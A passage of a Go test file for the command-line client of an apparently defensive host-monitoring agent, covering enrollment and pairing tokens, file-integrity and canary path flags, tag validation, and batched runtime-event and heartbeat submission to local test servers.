	assertSavedToken(t, stateFile, "stdin-token-1")

	captured := <-requests
	var sent EnrollRequest
	if err := json.Unmarshal(captured.body, &sent); err != nil {
		t.Fatalf("decode enroll request: %v", err)
	}
	if sent.EnrollmentToken != "stdin-secret" {
		t.Errorf("enrollment token = %q, want stdin-secret", sent.EnrollmentToken)
	}
}

func TestEnrollCommandWarnsForInlineToken(t *testing.T) {
	want := EnrollResponse{HostID: "host-1", AgentToken: "cli-token-1", WorkspaceID: "ws-1"}
	srv, requests := captureServer(t, http.StatusOK, want)
	stateFile := filepath.Join(t.TempDir(), "agent.token")

	code, stdout, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"enroll", "--server", srv.URL, "--enroll", "cli-secret", "--state-file", stateFile})
	})
	if code != 0 {
		t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
	}
	if !strings.Contains(stderr, enrollFlagWarning) {
		t.Errorf("stderr = %q, want %q", stderr, enrollFlagWarning)
	}
	if !strings.Contains(stdout, "Enrolled host host-1 in workspace ws-1") {
		t.Errorf("stdout = %q", stdout)
	}
	assertSavedToken(t, stateFile, "cli-token-1")

	captured := <-requests
	var sent EnrollRequest
	if err := json.Unmarshal(captured.body, &sent); err != nil {
		t.Fatalf("decode enroll request: %v", err)
	}
	if sent.EnrollmentToken != "cli-secret" {
		t.Errorf("enrollment token = %q, want cli-secret", sent.EnrollmentToken)
	}
}

func assertSavedToken(t *testing.T, path, want string) {
	t.Helper()
	got, err := loadAgentToken(path)
	if err != nil {
		t.Fatalf("loadAgentToken() error = %v", err)
	}
	if got != want {
		t.Fatalf("saved token = %q, want %q", got, want)
	}
	info, err := os.Stat(path)
	if err != nil {
		t.Fatalf("stat token file: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("token file mode = %o, want 600", perm)
	}
}

func TestScanFlagsFimPathAliasAndTags(t *testing.T) {
	t.Parallel()
	fs, sv := newScanFlagSet()
	if err := fs.Parse([]string{
		"--fim-paths", "/etc/a.conf",
		"--fim-path", "/opt/b.conf",
		"--tag", "env=prod",
		"--tag", "role=web",
	}); err != nil {
		t.Fatalf("parse: %v", err)
	}
	if want := []string{"/etc/a.conf", "/opt/b.conf"}; !reflect.DeepEqual([]string(sv.fimPaths), want) {
		t.Errorf("FIM paths = %v, want %v", sv.fimPaths, want)
	}
	wantTags := map[string]string{"env": "prod", "role": "web"}
	if !reflect.DeepEqual(sv.tags.values, wantTags) {
		t.Errorf("tags = %v, want %v", sv.tags.values, wantTags)
	}
}

func TestScanFlagsCanaryPathMerge(t *testing.T) {
	t.Parallel()
	fs, sv := newScanFlagSet()
	if err := fs.Parse([]string{
		"--canary-path", "/etc/vulnfrog/canary",
		"--canary-path", "/opt/traps/, /opt/traps",
		"--canary-path", "/",
	}); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.CanaryPaths = []string{"/etc/from-config", "/opt/traps"}
	mergeCanaryPaths(&cfg, setFlags(fs), sv.canaryPaths)
	want := []string{"/etc/from-config", "/opt/traps", "/etc/vulnfrog/canary"}
	if !reflect.DeepEqual(cfg.CanaryPaths, want) {
		t.Errorf("CanaryPaths = %v, want %v", cfg.CanaryPaths, want)
	}
}

func TestRunFlagsCanaryPathMerge(t *testing.T) {
	t.Parallel()
	fs, rv := newRunFlagSet()
	if err := fs.Parse([]string{
		"--canary-path", "/etc/canary-a",
		"--canary-path", "/etc/canary-b,/etc/canary-a",
	}); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.CanaryPaths = []string{"/etc/from-config"}
	rv.apply(fs, &cfg)
	want := []string{"/etc/from-config", "/etc/canary-a", "/etc/canary-b"}
	if !reflect.DeepEqual(cfg.CanaryPaths, want) {
		t.Errorf("CanaryPaths = %v, want %v", cfg.CanaryPaths, want)
	}
}

func TestRunFlagsFimPathAliasAndTags(t *testing.T) {
	t.Parallel()
	fs, rv := newRunFlagSet()
	if err := fs.Parse([]string{
		"--fim-paths", "/etc/a.conf",
		"--fim-path", "/opt/b.conf",
		"--tag", "env=prod",
		"--tag", "role=web",
	}); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.Tags = map[string]string{"region": "eu"}
	rv.apply(fs, &cfg)
	if want := []string{"/etc/a.conf", "/opt/b.conf"}; !reflect.DeepEqual(cfg.FIMPaths, want) {
		t.Errorf("FIMPaths = %v, want %v", cfg.FIMPaths, want)
	}
	wantTags := map[string]string{"region": "eu", "env": "prod", "role": "web"}
	if !reflect.DeepEqual(cfg.Tags, wantTags) {
		t.Errorf("Tags = %v, want %v", cfg.Tags, wantTags)
	}
}

func TestShipRuntimeEvents(t *testing.T) {
	t.Parallel()
	events := testRuntimeEvents()

	t.Run("ships and drains buffered events", func(t *testing.T) {
		t.Parallel()
		srv, requests := captureServer(t, http.StatusOK, RuntimeResponse{Accepted: len(events)})
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{})
		for _, evt := range events {
			sensor.Enqueue(evt)
		}

		if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
			t.Fatalf("shipRuntimeEvents() error = %v", err)
		}

		captured := <-requests
		if captured.path != runtimePath {
			t.Errorf("path = %s, want %s", captured.path, runtimePath)
		}
		if ce := captured.header.Get("Content-Encoding"); ce != "gzip" {
			t.Errorf("Content-Encoding = %q, want gzip", ce)
		}
		zr, err := gzip.NewReader(bytes.NewReader(captured.body))
		if err != nil {
			t.Fatalf("gzip.NewReader: %v", err)
		}
		raw, err := io.ReadAll(zr)
		if err != nil {
			t.Fatalf("read gzip body: %v", err)
		}
		var sent RuntimeRequest
		if err := json.Unmarshal(raw, &sent); err != nil {
			t.Fatalf("decode gzip body: %v", err)
		}
		if len(sent.Events) != len(events) {
			t.Fatalf("sent events = %d, want %d", len(sent.Events), len(events))
		}
		seenIDs := make(map[string]bool, len(sent.Events))
		for i := range sent.Events {
			id := sent.Events[i].ID
			if !strings.HasPrefix(id, "rte_") || len(id) <= len("rte_") {
				t.Fatalf("event %d ID = %q, want rte_ prefixed", i, id)
			}
			if seenIDs[id] {
				t.Fatalf("duplicate event ID %q", id)
			}
			seenIDs[id] = true
			sent.Events[i].ID = ""
		}
		if !reflect.DeepEqual(sent.Events, events) {
			t.Fatalf("sent events = %+v, want %+v", sent.Events, events)
		}
		if got := sensor.DrainEvents(); len(got) != 0 {
			t.Errorf("sensor still buffered %d events after ship", len(got))
		}
	})

	t.Run("no-op when empty", func(t *testing.T) {
		t.Parallel()
		var requests int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			atomic.AddInt32(&requests, 1)
			w.WriteHeader(http.StatusOK)
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{})

		if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
			t.Fatalf("shipRuntimeEvents() error = %v", err)
		}
		if got := atomic.LoadInt32(&requests); got != 0 {
			t.Errorf("submissions = %d, want 0", got)
		}
	})

	t.Run("batches up to 500 events", func(t *testing.T) {
		t.Parallel()
		var mu sync.Mutex
		var sizes []int
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			zr, err := gzip.NewReader(r.Body)
			if err != nil {
				t.Errorf("gzip.NewReader: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			defer zr.Close()
			raw, err := io.ReadAll(zr)
			if err != nil {
				t.Errorf("read gzip body: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			var req RuntimeRequest
			if err := json.Unmarshal(raw, &req); err != nil {
				t.Errorf("decode gzip body: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			mu.Lock()
			sizes = append(sizes, len(req.Events))
			mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 2000})
		for i := 0; i < 1205; i++ {
			sensor.Enqueue(models.RuntimeEvent{PID: uint32(i + 1)})
		}

		if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
			t.Fatalf("shipRuntimeEvents() error = %v", err)
		}
		mu.Lock()
		got := append([]int(nil), sizes...)
		mu.Unlock()
		if want := []int{500, 500, 205}; !reflect.DeepEqual(got, want) {
			t.Fatalf("batch sizes = %v, want %v", got, want)
		}
	})
}

func TestServerFlagOverridesConfig(t *testing.T) {
	t.Parallel()
	scanFs, sv := newScanFlagSet()
	if err := scanFs.Parse([]string{"--server", "http://scan.example:9000"}); err != nil {
		t.Fatalf("parse scan --server: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	overlayFlags(setFlags(scanFs), &cfg, *sv.server, "", "", "", nil)
	if cfg.ServerURL != "http://scan.example:9000" {
		t.Errorf("scan ServerURL = %q, want http://scan.example:9000", cfg.ServerURL)
	}

	runFs, rv := newRunFlagSet()
	if err := runFs.Parse([]string{"--server", "http://run.example:9000"}); err != nil {
		t.Fatalf("parse run --server: %v", err)
	}
	runCfg := config.DefaultAgentConfig()
	rv.apply(runFs, &runCfg)
	if runCfg.ServerURL != "http://run.example:9000" {
		t.Errorf("run ServerURL = %q, want http://run.example:9000", runCfg.ServerURL)
	}
}

func TestHubFlagRejected(t *testing.T) {
	for _, cmd := range []string{"pair", "enroll", "scan", "run"} {
		t.Run(cmd, func(t *testing.T) {
			code, _, stderr := captureCLIOutput(t, func() int {
				return runCLI([]string{cmd, "--hub", "http://127.0.0.1:1"})
			})
			if code != 2 {
				t.Fatalf("exit = %d, want 2 (stderr: %s)", code, stderr)
			}
			if !strings.Contains(stderr, "flag provided but not defined: -hub") {
				t.Errorf("stderr = %q, want unknown --hub flag error", stderr)
			}
		})
	}
}

func TestTagFlagsAWSStyle(t *testing.T) {
	t.Parallel()
	fs, sv := newScanFlagSet()
	if err := fs.Parse([]string{"--tag", "env=prod", "--tag", "pci", "--tag", "empty="}); err != nil {
		t.Fatalf("parse: %v", err)
	}
	if want := map[string]string{"env": "prod", "pci": "", "empty": ""}; !reflect.DeepEqual(sv.tags.values, want) {
		t.Errorf("tag values = %v, want %v", sv.tags.values, want)
	}

	cfg := config.DefaultAgentConfig()
	cfg.Tags = map[string]string{"region": "eu"}
	mergeTagFlags(&cfg, &sv.tags)
	tags, err := validatedTags(cfg.Tags)
	if err != nil {
		t.Fatalf("validatedTags() error = %v", err)
	}
	want := map[string]string{"region": "eu", "env": "prod", "pci": "", "empty": ""}
	if !reflect.DeepEqual(tags, want) {
		t.Errorf("validated tags = %v, want %v", tags, want)
	}

	empty, err := validatedTags(nil)
	if err != nil {
		t.Fatalf("validatedTags(nil) error = %v", err)
	}
	if empty == nil {
		t.Fatal("validatedTags(nil) = nil, want non-nil empty map")
	}
}

func TestInvalidTagFlagsFailBeforeNetwork(t *testing.T) {
	cases := []struct {
		name    string
		tag     string
		wantErr string
	}{
		{"invalid key", "bad key=v", "invalid character"},
		{"control character value", "env=bad\nvalue", "control characters"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			code, _, stderr := captureCLIOutput(t, func() int {
				return runCLI([]string{"enroll", "--server", "http://127.0.0.1:1", "--enroll", "token", "--tag", tc.tag})
			})
			if code != 2 {
				t.Fatalf("exit = %d, want 2 (stderr: %s)", code, stderr)
			}
			if !strings.Contains(stderr, tc.wantErr) {
				t.Errorf("stderr = %q, want %q", stderr, tc.wantErr)
			}
		})
	}
}

func TestConfigTagValidationFailsBeforeNetwork(t *testing.T) {
	tooMany := make([]string, 0, models.MaxHostTags+1)
	for i := 0; i <= models.MaxHostTags; i++ {
		tooMany = append(tooMany, "k"+strconv.Itoa(i)+"=v")
	}
	cases := []struct {
		name    string
		tags    string
		wantErr string
	}{
		{"too many tags", strings.Join(tooMany, ","), "maximum"},
		{"invalid key", "bad key=v", "invalid character"},
		{"invalid value", "env=bad\nvalue", "control characters"},
	}
	for _, cmd := range []string{"pair", "enroll", "scan", "run"} {
		for _, tc := range cases {
			t.Run(cmd+"/"+tc.name, func(t *testing.T) {
				t.Setenv("VULNFROG_TAGS", tc.tags)
				args := []string{cmd, "--server", "http://127.0.0.1:1"}
				if cmd == "enroll" {
					args = append(args, "--enroll", "token")
				}
				code, _, stderr := captureCLIOutput(t, func() int {
					return runCLI(args)
				})
				if code != 2 {
					t.Fatalf("exit = %d, want 2 (stderr: %s)", code, stderr)
				}
				if !strings.Contains(stderr, tc.wantErr) {
					t.Errorf("stderr = %q, want %q", stderr, tc.wantErr)
				}
			})
		}
	}
}

func TestScanSubmitSendsValidatedTags(t *testing.T) {
	srv, requests := captureServer(t, http.StatusOK, SnapshotResponse{SnapshotID: "snap-1", HostID: "host-1"})
	stateFile := filepath.Join(t.TempDir(), "agent.token")

	code, stdout, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{
			"scan", "--server", srv.URL, "--submit", "--token", "agent-token",
			"--state-file", stateFile, "--tag", "env=prod", "--tag", "pci",
		})
	})
	if code != 0 {
		t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
	}
	if !strings.Contains(stdout, "snapshot snap-1 submitted") {
		t.Errorf("stdout = %q, want snapshot summary", stdout)
	}

	captured := <-requests
	if captured.path != "/api/v1/ingest/snapshot" {
		t.Errorf("path = %s, want /api/v1/ingest/snapshot", captured.path)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer agent-token" {
		t.Errorf("Authorization = %q, want Bearer agent-token", auth)
	}
	if enc := captured.header.Get("Content-Encoding"); enc != "gzip" {
		t.Errorf("Content-Encoding = %q, want gzip", enc)
	}
	zr, err := gzip.NewReader(bytes.NewReader(captured.body))
	if err != nil {
		t.Fatalf("gzip.NewReader: %v", err)
	}
	defer zr.Close()
	rawBody, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("read gzipped snapshot: %v", err)
	}
	var sent SnapshotRequest
	if err := json.Unmarshal(rawBody, &sent); err != nil {
		t.Fatalf("decode snapshot request: %v", err)
	}
	if want := map[string]string{"env": "prod", "pci": ""}; !reflect.DeepEqual(sent.Tags, want) {
		t.Errorf("snapshot tags = %v, want %v", sent.Tags, want)
	}
}

func TestResolveAgentTokenRestoresPendingServerOverDefault(t *testing.T) {
	stubPairPollSleep(t)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case pairStartPath:
			_ = json.NewEncoder(w).Encode(PairStartResponse{
				PairingID:       "pair-default-override",
				PairingCode:     "PAIR-RESTORE",
				PollSecret:      "poll-secret",
				ExpiresAt:       time.Now().UTC().Add(10 * time.Minute),
				IntervalSeconds: 1,
			})
		case pairPollPath:
			_ = json.NewEncoder(w).Encode(PairPollResponse{
				Status:      "approved",
				HostID:      "host-restore",
				WorkspaceID: "ws-default",
				AgentToken:  "vfa_restored_token",
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()

	stateFile := filepath.Join(t.TempDir(), "agent.token")
	code, _, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"pair", "--non-blocking", "--server", srv.URL, "--state-file", stateFile})
	})
	if code != 0 {
		t.Fatalf("pair --non-blocking exit = %d, stderr = %s", code, stderr)
	}

	// DefaultAgentConfig initializes ServerURL to http://127.0.0.1:8080; non-explicit run must restore saved server.
	cfg := config.DefaultAgentConfig()
	if err := resolveAgentTokenWithServerSource(context.Background(), &cfg, stateFile, false); err != nil {
		t.Fatalf("resolveAgentTokenWithServerSource(explicit=false): %v", err)
	}
	if cfg.ServerURL != srv.URL || cfg.AgentToken != "vfa_restored_token" {
		t.Fatalf("cfg = (%q, %q), want (%q, vfa_restored_token)", cfg.ServerURL, cfg.AgentToken, srv.URL)
	}

	// Explicit mismatch must fail without deleting pending state.
	stateFile2 := filepath.Join(t.TempDir(), "agent2.token")
	code, _, stderr = captureCLIOutput(t, func() int {
		return runCLI([]string{"pair", "--non-blocking", "--server", srv.URL, "--state-file", stateFile2})
	})
	if code != 0 {
		t.Fatalf("pair2 exit = %d, stderr = %s", code, stderr)
	}
	cfg2 := config.DefaultAgentConfig()
	cfg2.ServerURL = "https://other.example.com"
	if err := resolveAgentTokenWithServerSource(context.Background(), &cfg2, stateFile2, true); err == nil {
		t.Fatal("expected error for explicit mismatched server")
	}
	if _, err := os.Stat(pendingPairingPath(stateFile2)); err != nil {
		t.Fatalf("pending file should remain after explicit server mismatch: %v", err)
	}
}

func TestPostureOptInFlagsRunScanAndCollectFacts(t *testing.T) {
	fs, rv := newRunFlagSet()
	if err := fs.Parse([]string{"--process-exe-inspection", "--container-preload-check"}); err != nil {
		t.Fatalf("parse run flags: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	rv.apply(fs, &cfg)
	if !cfg.ProcessExeInspection || !cfg.ContainerPreloadCheck {
		t.Fatalf("run flags not applied: exe=%v preload=%v", cfg.ProcessExeInspection, cfg.ContainerPreloadCheck)
	}

	fsDefault, rvDefault := newRunFlagSet()
	if err := fsDefault.Parse(nil); err != nil {
		t.Fatalf("parse default run flags: %v", err)
	}
	cfgDefault := config.DefaultAgentConfig()
	cfgDefault.ProcessExeInspection = true
	cfgDefault.ContainerPreloadCheck = true
	rvDefault.apply(fsDefault, &cfgDefault)
	if !cfgDefault.ProcessExeInspection || !cfgDefault.ContainerPreloadCheck {
		t.Fatalf("unset run flags dropped config values: %+v", cfgDefault)
	}

	nodeFs, nodeRv := newRunFlagSet()
	if err := nodeFs.Parse([]string{
		"--node-posture", "--node-name", "edge-01", "--host-root", "/host",
		"--process-exe-inspection", "--container-preload-check",
	}); err != nil {
		t.Fatalf("parse node posture flags: %v", err)
	}
	nodeCfg := config.DefaultAgentConfig()
	nodeRv.apply(nodeFs, &nodeCfg)
	if nodeCfg.ProcessExeInspection || nodeCfg.ContainerPreloadCheck {
		t.Fatalf("node posture did not force opt-ins false: exe=%v preload=%v", nodeCfg.ProcessExeInspection, nodeCfg.ContainerPreloadCheck)
	}

	var got collectors.Options
	origCollectAll := collectAllFn
	t.Cleanup(func() { collectAllFn = origCollectAll })
	collectAllFn = func(ctx context.Context, opts collectors.Options) models.SnapshotFacts {
		got = opts
		return models.SnapshotFacts{Host: models.HostMetadata{Hostname: "h"}, SnapshotMode: opts.Mode, CollectorReports: map[string]models.CollectorReport{}}
	}
	code, _, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{
			"scan", "--json",
			"--process-exe-inspection", "--container-preload-check",
			"--fim-paths", filepath.Join(t.TempDir(), "fim-missing"),
		})
	})
	if code != 0 {
		t.Fatalf("scan exit=%d stderr=%q", code, stderr)
	}
	if !got.ProcessExeInspection || !got.ContainerPreloadCheck {
		t.Fatalf("collectFacts options = %+v, want both opt-ins true", got)
	}

	nodeCfg.NodePosture = true
	collected := collectFacts(context.Background(), nodeCfg, models.SnapshotModeFast, nil)
	if collected.SnapshotMode != models.SnapshotModeFast {
		t.Fatalf("SnapshotMode = %q", collected.SnapshotMode)
	}
	if got.ProcessExeInspection || got.ContainerPreloadCheck {
		t.Fatalf("collectFacts node posture options = %+v, want both opt-ins false", got)
	}
}

func TestFastSnapshotFingerprintIgnoresObservationPointers(t *testing.T) {
	nowA := time.Date(2026, 12, 22, 10, 0, 0, 0, time.UTC)
	nowB := nowA.Add(time.Hour)
	build := func(at time.Time) models.SnapshotFacts {
		return models.SnapshotFacts{
			SnapshotMode: models.SnapshotModeFast,
			Host: models.HostMetadata{
				Hostname:          "web-1",
				KernelObservation: &models.Observation{State: models.ObservationStatePresent, SchemaVersion: 1, ObservedAt: &at},
			},
			Processes: []models.ProcessInfo{{
				PID: 1, Comm: "init",
				ExeObservation: &models.Observation{State: models.ObservationStatePresent, SchemaVersion: 1, ObservedAt: &at},
			}},
			Docker: models.DockerPosture{Containers: []models.DockerContainer{{
				ID: "c1",
				PreloadObservation: &models.Observation{
					State: models.ObservationStateUnknown, Reason: models.ObservationReasonSkipped, SchemaVersion: 1, ObservedAt: &at,
				},
			}}},
			FIM: []models.FIMEntry{{
				Path: "/etc/passwd", Exists: true,
				Observation: &models.Observation{State: models.ObservationStatePresent, SchemaVersion: 1, ObservedAt: &at},
			}},
			CollectorReports: map[string]models.CollectorReport{
				"processes": {
					Status: models.CollectorStatusPartial, Truncated: true,
					Observation: &models.Observation{
						State: models.ObservationStateUnknown, Reason: models.ObservationReasonTruncated, SchemaVersion: 1, ObservedAt: &at,
					},
				},
			},
		}
	}
	a := build(nowA)
	b := build(nowB)
	ha := fastSnapshotFingerprint(a, nil)
	hb := fastSnapshotFingerprint(b, nil)
	if ha == "" || ha != hb {
		t.Fatalf("observation timestamps changed fingerprint: %q vs %q", ha, hb)
	}
	checkUnchanged := func(label string, obs *models.Observation) {
		t.Helper()
		if obs == nil || obs.ObservedAt == nil || !obs.ObservedAt.Equal(nowA) {
			t.Fatalf("%s observation mutated: %+v", label, obs)
		}
	}
	checkUnchanged("host kernel", a.Host.KernelObservation)
	checkUnchanged("process exe", a.Processes[0].ExeObservation)
	checkUnchanged("container preload", a.Docker.Containers[0].PreloadObservation)
	checkUnchanged("fim", a.FIM[0].Observation)
	checkUnchanged("collector report", a.CollectorReports["processes"].Observation)

	b.FIM[0].Observation.State = models.ObservationStateAbsent
	if hc := fastSnapshotFingerprint(b, nil); hc == ha {
		t.Fatal("changed FIM observation state must change fingerprint")
	}
}

func TestRunFlagRetainProcessArgs(t *testing.T) {
	t.Parallel()
	fs, rv := newRunFlagSet()
	if err := fs.Parse(nil); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	rv.apply(fs, &cfg)
	if cfg.RetainProcessArgs {
		t.Error("RetainProcessArgs = true by default, want false")
	}

	fs2, rv2 := newRunFlagSet()
	if err := fs2.Parse([]string{"--retain-process-args"}); err != nil {
		t.Fatalf("parse opt-in flag: %v", err)
	}
	cfg2 := config.DefaultAgentConfig()
	rv2.apply(fs2, &cfg2)
	if !cfg2.RetainProcessArgs {
		t.Error("RetainProcessArgs = false after --retain-process-args, want true")
	}

	fs3, sv3 := newScanFlagSet()
	if err := fs3.Parse([]string{"--retain-process-args"}); err != nil {
		t.Fatalf("parse scan opt-in flag: %v", err)
	}
	if !*sv3.retainArgs {
		t.Error("scan retainArgs = false after --retain-process-args, want true")
	}
}

func TestRunDaemonHeartbeatsNotBlockedBySlowSnapshotAndDistinctUptime(t *testing.T) {
	origUptime := hostUptimeFn
	origCollect := collectFactsFn
	hostUptimeFn = func() int64 { return 90000 }

	snapStarted := make(chan struct{})
	releaseSnap := make(chan struct{})
	var snapOnce sync.Once
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		snapOnce.Do(func() { close(snapStarted) })
		select {
		case <-releaseSnap:
		case <-ctx.Done():
		}
		return models.SnapshotFacts{SnapshotMode: mode}
	}

	var hbMu sync.Mutex
	var heartbeats []HeartbeatRequest
	hbSeen := make(chan struct{}, 8)

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case snapshotPath:
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_1", PostureScore: 95})
		case "/api/v1/ingest/heartbeat":
			var req HeartbeatRequest
			_ = json.NewDecoder(r.Body).Decode(&req)
			hbMu.Lock()
			heartbeats = append(heartbeats, req)
			hbMu.Unlock()
			select {
			case hbSeen <- struct{}{}:
			default:
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.Heartbeat = 25 * time.Millisecond
	cfg.Interval = time.Hour
	cfg.InventoryInterval = time.Hour
	cfg.LogsEnabled = false
	cfg.EBPFEnabled = false

	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithClient(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}))
	}()
	var releaseOnce sync.Once
	stopDaemon := func() int {
		releaseOnce.Do(func() { close(releaseSnap) })
		cancel()
		return <-done
	}
	t.Cleanup(func() {
		hostUptimeFn = origUptime
		collectFactsFn = origCollect
	})

	select {
	case <-snapStarted:
	case <-time.After(3 * time.Second):
		stopDaemon()
		t.Fatal("snapshot lane never started")
	}

	// Heartbeat lane must fire repeatedly while snapshot collection is stalled.
	for range 2 {
		select {
		case <-hbSeen:
		case <-time.After(2 * time.Second):
			stopDaemon()
			t.Fatal("timed out waiting for heartbeats during blocked snapshot")
		}
	}
	hbMu.Lock()
	got := append([]HeartbeatRequest(nil), heartbeats...)
	hbMu.Unlock()

	if code := stopDaemon(); code != 0 {
		t.Fatalf("runDaemonWithClient exit = %d, want 0", code)
	}
	if len(got) < 2 {
		t.Fatalf("heartbeats during blocked snapshot = %d, want >= 2", len(got))
	}
	if got[0].UptimeSeconds != 90000 || got[0].AgentUptimeSeconds == nil || *got[0].AgentUptimeSeconds >= 60 {
		t.Fatalf("heartbeat uptime split wrong: %+v", got[0])
	}
}

func TestRunDaemonFirstHeartbeatSendsAgentUptimeZero(t *testing.T) {
	origCollect := collectFactsFn
	t.Cleanup(func() { collectFactsFn = origCollect })
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		return models.SnapshotFacts{SnapshotMode: mode}
	}

	type capturedHeartbeat struct {
		keys map[string]json.RawMessage
		req  HeartbeatRequest
	}
	heartbeats := make(chan capturedHeartbeat, 4)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case snapshotPath:
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_1", PostureScore: 100})
		case "/api/v1/ingest/heartbeat":
			raw, err := io.ReadAll(r.Body)
			if err != nil {
				t.Errorf("read heartbeat: %v", err)
			}
			var keys map[string]json.RawMessage
			if err := json.Unmarshal(raw, &keys); err != nil {
				t.Errorf("decode heartbeat keys: %v", err)
			}
			var req HeartbeatRequest
			if err := json.Unmarshal(raw, &req); err != nil {
				t.Errorf("decode heartbeat: %v", err)
			}
			heartbeats <- capturedHeartbeat{keys: keys, req: req}
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.Heartbeat = time.Hour
	cfg.Interval = time.Hour
	cfg.LogsEnabled = false
	cfg.EBPFEnabled = false

	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithClient(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}))
	}()
	var stopOnce sync.Once
	var exitCode int
	stop := func() int {
		stopOnce.Do(func() {
			cancel()
			exitCode = <-done
		})
		return exitCode
	}
	defer func() { _ = stop() }()

	select {
	case got := <-heartbeats:
		if _, ok := got.keys["agent_uptime_seconds"]; !ok {
			t.Fatalf("heartbeat JSON missing agent_uptime_seconds: %v", got.keys)
		}
		if got.req.AgentUptimeSeconds == nil || *got.req.AgentUptimeSeconds != 0 {
			t.Fatalf("first heartbeat agent_uptime_seconds = %v, want 0", got.req.AgentUptimeSeconds)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("first heartbeat was not sent")
	}
	if code := stop(); code != 0 {
		t.Fatalf("runDaemonWithClient exit = %d, want 0", code)
	}
}

func TestRunDaemonTriggerSubmitsImmediateFullSnapshot(t *testing.T) {
	origCollect := collectFactsFn
	t.Cleanup(func() { collectFactsFn = origCollect })
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		return models.SnapshotFacts{SnapshotMode: mode, Host: models.HostMetadata{Hostname: "web-1"}}
	}

	snaps := make(chan SnapshotRequest, 8)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case snapshotPath:
			zr, err := gzip.NewReader(r.Body)
			if err != nil {
				t.Errorf("gzip.NewReader: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			raw, err := io.ReadAll(zr)
			_ = zr.Close()
			if err != nil {
				t.Errorf("read snapshot: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			var req SnapshotRequest
			if err := json.Unmarshal(raw, &req); err != nil {
				t.Errorf("decode snapshot: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			snaps <- req
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_1", PostureScore: 100})
		case "/api/v1/ingest/heartbeat":
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.Interval = time.Hour
	cfg.InventoryInterval = 24 * time.Hour
